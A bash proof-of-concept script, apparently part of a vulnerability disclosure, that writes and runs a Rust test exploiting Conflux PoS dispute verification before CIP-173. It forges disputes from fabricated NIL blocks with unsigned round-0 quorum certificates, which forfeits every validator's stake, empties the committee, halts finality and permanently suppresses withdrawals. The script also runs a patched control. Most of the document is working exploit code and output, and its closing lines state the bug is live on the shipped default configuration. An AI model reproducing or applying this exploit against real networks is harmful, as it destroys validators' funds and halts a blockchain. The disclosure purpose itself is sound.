#!/usr/bin/env bash
# ============================================================================
# poc.sh — Single-file PoC runner for FINDING 1
#   Conflux PoS: Forged-Dispute Stake Forfeiture (pre-CIP-173)
#
# What this does:
#   1. Drops a Rust integration test into the `executor` crate that drives
#      the REAL execution pipeline (real BLS12-381 signatures, real BCS,
#      real PosState, real verify_dispute / forfeit_node / next_view).
#   2. Runs it TWICE (POS_STATE_CONFIG is set-once per process):
#        - VULNERABLE mode : shipped default config (cip173_transition_view
#                            = u64::MAX) -> forged NIL-block disputes are
#                            ACCEPTED -> stake forfeited -> PoS halt.
#        - FIXED mode      : cip173_transition_view = 0 -> the identical
#                            attack is REJECTED (control).
#   3. Prints BEFORE / AFTER / FINAL-IMPACT snapshots for both runs.
#
# The attack needs NO victim key material and NO real equivocation:
# two fabricated NIL blocks carrying round-0 QuorumCerts pass the pre-gate
# `verify_dispute` because (a) NIL blocks skip the proposer-signature check
# and (b) the round-0 QC fast path verifies no signatures, and (c) the
# pre-gate branch never compares the two block ids.
#
# Usage:  ./poc.sh          (run from the repository root)
# ============================================================================
set -euo pipefail

# ---------------------------------------------------------------------------
# 0. Locate repo root and the executor crate
# ---------------------------------------------------------------------------
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
EXECUTOR_DIR="$ROOT_DIR/crates/pos/consensus/executor"
TEST_DIR="$EXECUTOR_DIR/tests"
TEST_FILE="$TEST_DIR/dispute_forfeit_poc.rs"

if [[ ! -d "$EXECUTOR_DIR" ]]; then
    echo "[!] executor crate not found at: $EXECUTOR_DIR" >&2
    echo "    run this script from the repository root." >&2
    exit 1
fi
mkdir -p "$TEST_DIR"

# ---------------------------------------------------------------------------
# 1. Dependency check (guidance only; does not hard-fail on system libs)
# ---------------------------------------------------------------------------
echo "=================================================================="
echo " [1/5] Checking toolchain"
echo "=================================================================="
if ! command -v cargo >/dev/null 2>&1; then
    echo "[!] cargo not found. Install Rust: https://rustup.rs" >&2
    exit 1
fi
echo "    cargo : $(cargo --version)"
echo "    rustc : $(rustc --version)"
echo "    note  : building diem-crypto needs OpenSSL (libssl-dev/pkg-config);"
echo "            rocksdb needs clang/libclang. Install if the build fails."

# ---------------------------------------------------------------------------
# 2. Detect the executor crate (lib) name for the `use ...::vm::verify_dispute`
# ---------------------------------------------------------------------------
CRATE_NAME="$(awk -F\" '/^name[[:space:]]*=/{print $2; exit}' "$EXECUTOR_DIR/Cargo.toml" | tr '-' '_')"
CRATE_NAME="${CRATE_NAME:-executor}"
echo ""
echo "=================================================================="
echo " [2/5] Executor crate name resolved to: '$CRATE_NAME'"
echo "=================================================================="

# ---------------------------------------------------------------------------
# 3. Write the Rust PoC (real crypto + real state machine)
# ---------------------------------------------------------------------------
echo ""
echo "=================================================================="
echo " [3/5] Writing Rust PoC -> $TEST_FILE"
echo "=================================================================="
cat > "$TEST_FILE" <<'RUST_EOF'
//! ============================================================================
//! LOCAL PoC — Conflux PoS: FORGED-DISPUTE STAKE FORFEITURE (Finding 1)
//! ============================================================================
//! Drives the REAL execution pipeline with REAL BLS/BCS. No stubs, no mocks.
//!
//! Chain of calls reproduced exactly as a validator runs them:
//!   check_signature -> validate_dispute_simple -> verify_dispute
//!     -> validate_dispute -> to_event/decode_dispute_event -> forfeit_node
//!     -> next_view / get_committee_at -> withdrawal (unlock) suppression
//!
//! Run twice (POS_STATE_CONFIG is set-once per process):
//!   POC_CIP173_VIEW=max cargo test --test dispute_forfeit_poc -- --nocapture
//!   POC_CIP173_VIEW=0   cargo test --test dispute_forfeit_poc -- --nocapture
use std::{collections::BTreeMap, convert::TryFrom};

use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{
    hash::{CryptoHash, HashValue},
    PrivateKey,
};
use diem_types::{
    account_address::{from_consensus_public_key, AccountAddress},
    block_info::{BlockInfo, PivotBlockDecision},
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::{
        decode_dispute_event,
        pos_state_config::{PosStateConfig, PosStateConfigTrait, POS_STATE_CONFIG},
        NodeID, PosState, UnlockEvent,
    },
    transaction::{ConflictSignature, DisputePayload, RawTransaction},
    validator_config::{
        ConsensusPrivateKey, ConsensusPublicKey, ConsensusVRFPrivateKey,
        ConsensusVRFPublicKey,
    },
};

use EXECUTOR_CRATE_PLACEHOLDER::vm::verify_dispute;

// --- Shipped-default PosStateConfig values ---------------------------------
const M: u64 = u64::MAX;
const ROUND_PER_TERM: u64 = 60;
const TERM_MAX_SIZE: usize = 10_000;
const TERM_ELECTED_SIZE: usize = 50;
const IN_QUEUE: u64 = 10_080;
const OUT_QUEUE: u64 = 10_080;

// --- Scenario ---------------------------------------------------------------
const NUM_VALIDATORS: usize = 6;
const VOTES: u64 = 1_000; // 1 vote == 1000 CFX  =>  1,000,000 CFX staked each
const ATTACK_VIEW: u64 = 100; // term 1, epoch 2
const NEXT_TERM_VIEW: u64 = 120; // term 2 boundary -> new committee
const RETIRE_VIEW: u64 = 121;

fn bls_key(seed: u8) -> ConsensusPrivateKey {
    let mut b = [0u8; 32];
    b[0] = 0x01;
    b[31] = seed;
    ConsensusPrivateKey::try_from(&b[..]).expect("valid BLS scalar")
}
fn vrf_key(seed: u8) -> ConsensusVRFPrivateKey {
    let mut b = [0u8; 32];
    b[31] = seed;
    ConsensusVRFPrivateKey::try_from(&b[..]).expect("valid VRF scalar")
}

struct Actor {
    name: String,
    sk: ConsensusPrivateKey,
    pk: ConsensusPublicKey,
    vrf_pk: ConsensusVRFPublicKey,
    addr: AccountAddress,
}
fn actor(name: &str, seed: u8) -> Actor {
    let sk = bls_key(seed);
    let pk = sk.public_key();
    let vrf_pk = vrf_key(seed).public_key();
    let addr = from_consensus_public_key(&pk, &vrf_pk);
    Actor { name: name.into(), sk, pk, vrf_pk, addr }
}

/// Round-0 QuorumCert: `QuorumCert::verify` short-circuits on round 0 and
/// checks NO signatures. This is the bypass the fabricated NIL blocks ride on.
fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(
        epoch,
        0,
        HashValue::new([tag; 32]),
        HashValue::zero(),
        0,
        0,
        None,
        None,
    );
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn banner(s: &str) {
    println!("\n{}", "=".repeat(92));
    println!("  {}", s);
    println!("{}", "=".repeat(92));
}

fn snapshot(state: &PosState, actors: &[Actor], title: &str) {
    banner(title);
    println!(
        "  view = {}    epoch = {}",
        state.current_view(),
        state.epoch_state().epoch
    );
    println!(
        "  {:<13}{:>12}{:>12}{:>12}{:>14}",
        "actor", "available", "unlocked", "forfeited", "exempt"
    );
    println!("  {}", "-".repeat(63));
    for a in actors {
        let ls = state.account_node_data(a.addr).unwrap().lock_status();
        println!(
            "  {:<13}{:>12}{:>12}{:>12}{:>14}",
            a.name,
            ls.available_votes(),
            ls.unlocked_votes(),
            ls.forfeited(),
            match ls.exempt_from_forfeit() {
                None => "None".to_string(),
                Some(v) => format!("Some({})", v),
            }
        );
    }
    let v = state.epoch_state().verifier();
    println!(
        "\n  ACTIVE COMMITTEE: members = {}   total_power = {}   quorum = {}",
        v.len(),
        v.total_voting_power(),
        v.quorum_voting_power()
    );
}

/// Advance the chain one view at a time via next_view() (exactly as the
/// executor does). Returns (epoch_changes, unlock_events_for_watch).
fn advance(
    state: &mut PosState,
    target: u64,
    watch: AccountAddress,
    verbose: bool,
) -> (Vec<(u64, u64, usize, u64)>, usize) {
    let mut epochs = vec![];
    let mut unlocks = 0usize;
    while state.current_view() < target {
        let es = state.next_view().expect("next_view");
        for ev in state.get_unlock_events() {
            if *ev.key() == UnlockEvent::event_key() {
                if let Ok(u) = UnlockEvent::from_bytes(ev.event_data()) {
                    if u.node_id == watch {
                        unlocks += 1;
                    }
                }
            }
        }
        if let Some(es) = es {
            let v = es.verifier();
            epochs.push((state.current_view(), es.epoch, v.len(), v.total_voting_power()));
            if verbose {
                println!(
                    "    [epoch change] view={:<5} epoch={:<3} committee_members={:<3} total_power={}",
                    state.current_view(),
                    es.epoch,
                    v.len(),
                    v.total_voting_power()
                );
            }
        }
    }
    (epochs, unlocks)
}

#[test]
fn dispute_forfeit_poc() {
    // ---- configuration -----------------------------------------------------
    let cip173: u64 = match std::env::var("POC_CIP173_VIEW")
        .unwrap_or_else(|_| "max".into())
        .as_str()
    {
        "max" => M,
        other => other.parse().expect("POC_CIP173_VIEW must be 'max' or a u64"),
    };
    let vulnerable = cip173 == M;

    POS_STATE_CONFIG
        .set(PosStateConfig::new(
            ROUND_PER_TERM,
            TERM_MAX_SIZE,
            TERM_ELECTED_SIZE,
            IN_QUEUE,
            OUT_QUEUE,
            M, 0, 0, // cip99 inert
            M, M, // nonce limit inert
            M, 0, 0, ROUND_PER_TERM, // cip136 inert
            M, // cip156_transition_view = default -> FreezeWithdrawable
            M, // cip156_dispute_locked_views = default
            cip173,
        ))
        .expect("POS_STATE_CONFIG set once");

    banner("Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)");
    println!(
        "  mode                        : {}",
        if vulnerable { "VULNERABLE (pre-CIP-173, shipped default)" } else { "FIXED (CIP-173 active)" }
    );
    println!(
        "  pos_cip173_transition_view  : {}",
        if cip173 == M { "u64::MAX (never activates)".to_string() } else { cip173.to_string() }
    );
    println!("  pos_cip156_transition_view  : u64::MAX  =>  forfeit rule = FreezeWithdrawable");
    println!("  round_per_term              : {}", ROUND_PER_TERM);
    println!("  out_queue_locked_views      : {}", OUT_QUEUE);

    // ---- NORMAL FLOW: genesis committee + attacker registration -----------
    banner("STEP 1 — NORMAL FLOW: genesis committee + attacker registers (min stake)");
    let victims: Vec<Actor> = (0..NUM_VALIDATORS)
        .map(|i| actor(&format!("validator{}", i + 1), (i + 1) as u8))
        .collect();
    let attacker = actor("attacker", 200);

    let initial_nodes: Vec<(NodeID, u64)> = victims
        .iter()
        .map(|a| (NodeID::new(a.pk.clone(), a.vrf_pk.clone()), VOTES))
        .collect();
    let initial_committee: Vec<(AccountAddress, u64)> =
        victims.iter().map(|a| (a.addr, VOTES)).collect();

    let mut state = PosState::new(
        vec![0u8; 32],
        initial_nodes,
        initial_committee,
        PivotBlockDecision::default(),
    );
    // Attacker joins through the same permissionless events PoW staking produces.
    state
        .register_node(NodeID::new(attacker.pk.clone(), attacker.vrf_pk.clone()))
        .expect("register attacker");
    state
        .update_voting_power(&attacker.addr, 1)
        .expect("attacker stake");
    println!(
        "  {} validators staked {} votes each ({} CFX each)",
        NUM_VALIDATORS,
        VOTES,
        VOTES * 1000
    );
    println!(
        "  attacker registered with 1 vote ({} CFX). No proposer/operator role.",
        1000
    );

    advance(&mut state, ATTACK_VIEW, victims[0].addr, true);

    let mut all: Vec<Actor> = Vec::new();
    for a in &victims {
        all.push(Actor {
            name: a.name.clone(),
            sk: bls_key(0),
            pk: a.pk.clone(),
            vrf_pk: a.vrf_pk.clone(),
            addr: a.addr,
        });
    }
    all.push(Actor {
        name: "attacker".into(),
        sk: bls_key(0),
        pk: attacker.pk.clone(),
        vrf_pk: attacker.vrf_pk.clone(),
        addr: attacker.addr,
    });

    snapshot(&state, &all, "BEFORE EXPLOIT — healthy chain");
    let before_power = state.epoch_state().verifier().total_voting_power();
    assert_eq!(before_power, (NUM_VALIDATORS as u64) * VOTES);

    // ---- ATTACK: one ordinary Dispute tx per victim ------------------------
    banner("STEP 2 — ATTACK: one Dispute tx per victim, evidence = 2 FABRICATED NIL blocks");
    println!("  Victim contributes only its PUBLIC registry keys. Nothing else.");
    let epoch = state.epoch_state().epoch;
    let view = state.current_view();
    let mut accepted = 0usize;

    for v in &victims {
        let na = Block::new_nil(2, round0_qc(epoch, 1));
        let nb = Block::new_nil(2, round0_qc(epoch, 2));
        assert_ne!(na.id(), nb.id(), "fabricated blocks must differ");

        let payload = DisputePayload {
            address: v.addr,
            bls_pub_key: v.pk.clone(),
            vrf_pub_key: v.vrf_pk.clone(),
            conflicting_votes: ConflictSignature::Proposal((
                bcs::to_bytes(&na).unwrap(),
                bcs::to_bytes(&nb).unwrap(),
            )),
        };

        // (a) mempool admission — attacker signs with its OWN key
        let signed = RawTransaction::new_dispute(attacker.addr, payload.clone())
            .sign(&attacker.sk)
            .expect("attacker signs")
            .into_inner();
        assert!(
            state.validate_dispute_simple(&attacker.addr, &attacker.pk).is_none(),
            "mempool must admit a registered sender"
        );
        // (b) real BLS signature verification
        signed.check_signature().expect("real BLS signature verifies");

        // (c) execute-time evidence verification  <- THE VULNERABLE GATE
        match verify_dispute(&payload, view) {
            None => {
                println!("  {:<12} mempool=OK sig=OK verify_dispute=None  ->  REJECTED", v.name);
            }
            Some(offense_epoch) => {
                // (d) execute-time state validation
                state.validate_dispute(&payload, offense_epoch).expect("validate_dispute");
                // (e) event emission + decoding, exactly as process_vm_outputs does
                let event = if POS_STATE_CONFIG.cip173_active(view) {
                    payload.to_event_v2(offense_epoch)
                } else {
                    payload.to_event()
                };
                let (node_id, off) = decode_dispute_event(&event).unwrap().unwrap();
                assert_eq!(node_id, v.addr);
                // (f) apply the penalty
                state.forfeit_node(&node_id, off).expect("forfeit");
                accepted += 1;
                println!(
                    "  {:<12} mempool=OK sig=OK verify_dispute=Some({})  ->  FORFEITED",
                    v.name, offense_epoch
                );
            }
        }
    }

    snapshot(&state, &all, "AFTER EXPLOIT — same view, immediate effect");

    if vulnerable {
        assert_eq!(accepted, NUM_VALIDATORS, "all victims must be forfeited");
        for v in &victims {
            let ls = state.account_node_data(v.addr).unwrap().lock_status();
            assert_eq!(ls.available_votes(), 0);
            assert!(ls.exempt_from_forfeit().is_some());
        }
        println!("\n  NOTE: the epoch's committee verifier is cached, so the chain keeps");
        println!("        producing blocks until the next term boundary.");
    } else {
        assert_eq!(accepted, 0, "CIP-173 must reject fabricated NIL evidence");
        for v in &victims {
            let ls = state.account_node_data(v.addr).unwrap().lock_status();
            assert_eq!(ls.available_votes(), VOTES);
            assert!(ls.exempt_from_forfeit().is_none());
        }
        println!("\n  CONTROL PASSED: no victim was touched.");
    }

    // ---- FINAL IMPACT 1: next term boundary -> can the chain form quorum? --
    banner("STEP 3 — NEXT TERM BOUNDARY: can the chain still form a quorum?");
    let (eps, _) = advance(&mut state, NEXT_TERM_VIEW, victims[0].addr, true);
    let last = eps.last().expect("a new epoch must start at the term boundary");
    println!(
        "\n  new epoch {}  ->  committee_members = {}   total_power = {}",
        last.1, last.2, last.3
    );
    if vulnerable {
        assert_eq!(last.2, 0, "committee must be empty");
        assert_eq!(last.3, 0, "total voting power must be 0");
        println!("  >>> NO VALIDATOR HAS VOTING POWER. No QC can be formed.");
        println!("  >>> PoS FINALITY HALTS. PoW blocks can no longer be finalized.");
    } else {
        assert!(last.3 > 0, "committee must stay intact");
        println!("  >>> Committee intact. Chain continues normally.");
    }

    // ---- FINAL IMPACT 2: withdrawal maturity -> does the victim get paid? ---
    banner("STEP 4 — WITHDRAWAL MATURITY: does the victim ever recover its funds?");
    advance(&mut state, RETIRE_VIEW, victims[0].addr, false);
    state.retire_node(&victims[0].addr, VOTES).expect("victim requests withdrawal");
    let exit = state.current_view() + OUT_QUEUE;
    println!(
        "  validator1 requests withdrawal of {} votes at view {}  (maturity = {})",
        VOTES,
        state.current_view(),
        exit
    );
    println!("  advancing {} views (the real lock period)...", exit - state.current_view());
    let (_, unlocks) = advance(&mut state, exit, victims[0].addr, false);

    let ls = state.account_node_data(victims[0].addr).unwrap().lock_status();
    println!("\n  at maturity view {}:", state.current_view());
    println!("    unlocked_votes()                 = {}", ls.unlocked_votes());
    println!("    forfeited()                      = {}", ls.forfeited());
    println!("    UnlockEvent emitted for victim1  = {}", unlocks);

    if vulnerable {
        assert_eq!(unlocks, 0, "unlock signal must be suppressed forever");
        assert_eq!(ls.unlocked_votes(), 0);
        assert_eq!(ls.forfeited(), VOTES);
        println!("\n  >>> The PoS side NEVER tells the PoW staking contract to release.");
        println!("  >>> {} CFX permanently unreleasable per victim.", VOTES * 1000);
    } else {
        assert_eq!(unlocks, 1, "unlock signal must fire");
        assert_eq!(ls.unlocked_votes(), VOTES);
        println!("\n  >>> Withdrawal released normally.");
    }

    // ---- VERDICT -----------------------------------------------------------
    banner("VERDICT");
    if vulnerable {
        println!("  attacker cost      : {} CFX stake + {} ordinary transactions", 1000, NUM_VALIDATORS);
        println!("  victim material    : PUBLIC registry keys only");
        println!("  real equivocation  : NONE");
        println!("  stake destroyed    : {} CFX", (NUM_VALIDATORS as u64) * VOTES * 1000);
        println!("  chain outcome      : PoS finality HALT at the next term boundary");
        println!("  RESULT             : VULNERABILITY CONFIRMED (pre-CIP-173)");
    } else {
        println!("  same attack, CIP-173 active  : REJECTED at verify_dispute()");
        println!("  RESULT             : FIX CONFIRMED EFFECTIVE ONCE ACTIVATED");
    }
    println!();
}
RUST_EOF

# substitute the real crate name into the `use ...::vm::verify_dispute` line
sed -i.bak "s/EXECUTOR_CRATE_PLACEHOLDER/${CRATE_NAME}/g" "$TEST_FILE" && rm -f "$TEST_FILE.bak"
echo "    written. crate reference -> ${CRATE_NAME}::vm::verify_dispute"

# ---------------------------------------------------------------------------
# 4. Run VULNERABLE mode (shipped default config)
# ---------------------------------------------------------------------------
echo ""
echo "=================================================================="
echo " [4/5] RUN 1/2 — VULNERABLE (cip173_transition_view = u64::MAX)"
echo "=================================================================="
OUT_DIR="$ROOT_DIR/poc-output"
mkdir -p "$OUT_DIR"
(
    cd "$EXECUTOR_DIR"
    POC_CIP173_VIEW=max cargo test --release --test dispute_forfeit_poc \
        -- --nocapture --test-threads=1
) 2>&1 | tee "$OUT_DIR/vulnerable.txt"

# ---------------------------------------------------------------------------
# 5. Run FIXED mode (CIP-173 active) — the control
# ---------------------------------------------------------------------------
echo ""
echo "=================================================================="
echo " [5/5] RUN 2/2 — FIXED (cip173_transition_view = 0)"
echo "=================================================================="
(
    cd "$EXECUTOR_DIR"
    POC_CIP173_VIEW=0 cargo test --release --test dispute_forfeit_poc \
        -- --nocapture --test-threads=1
) 2>&1 | tee "$OUT_DIR/fixed.txt"

# ---------------------------------------------------------------------------
# 6. Summary
# ---------------------------------------------------------------------------
echo ""
echo "=================================================================="
echo " SUMMARY"
echo "=================================================================="
echo " Vulnerable run : $OUT_DIR/vulnerable.txt"
echo " Fixed run      : $OUT_DIR/fixed.txt"
echo ""
echo " --- verdict lines ---"
grep -h "RESULT" "$OUT_DIR/vulnerable.txt" "$OUT_DIR/fixed.txt" || true
echo ""
echo " Interpretation:"
echo "   * RUN 1 shows a registered staker (1 vote) forfeiting the ENTIRE"
echo "     committee with forged NIL-block disputes -> quorum=0 -> PoS HALT,"
echo "     and withdrawal signals suppressed forever (funds unreleasable)."
echo "   * RUN 2 shows the identical attack REJECTED once CIP-173 is active."
echo "   * The bug is live TODAY on any chain whose cip173_transition_view is"
echo "     unscheduled (default u64::MAX), which is exactly the shipped config."
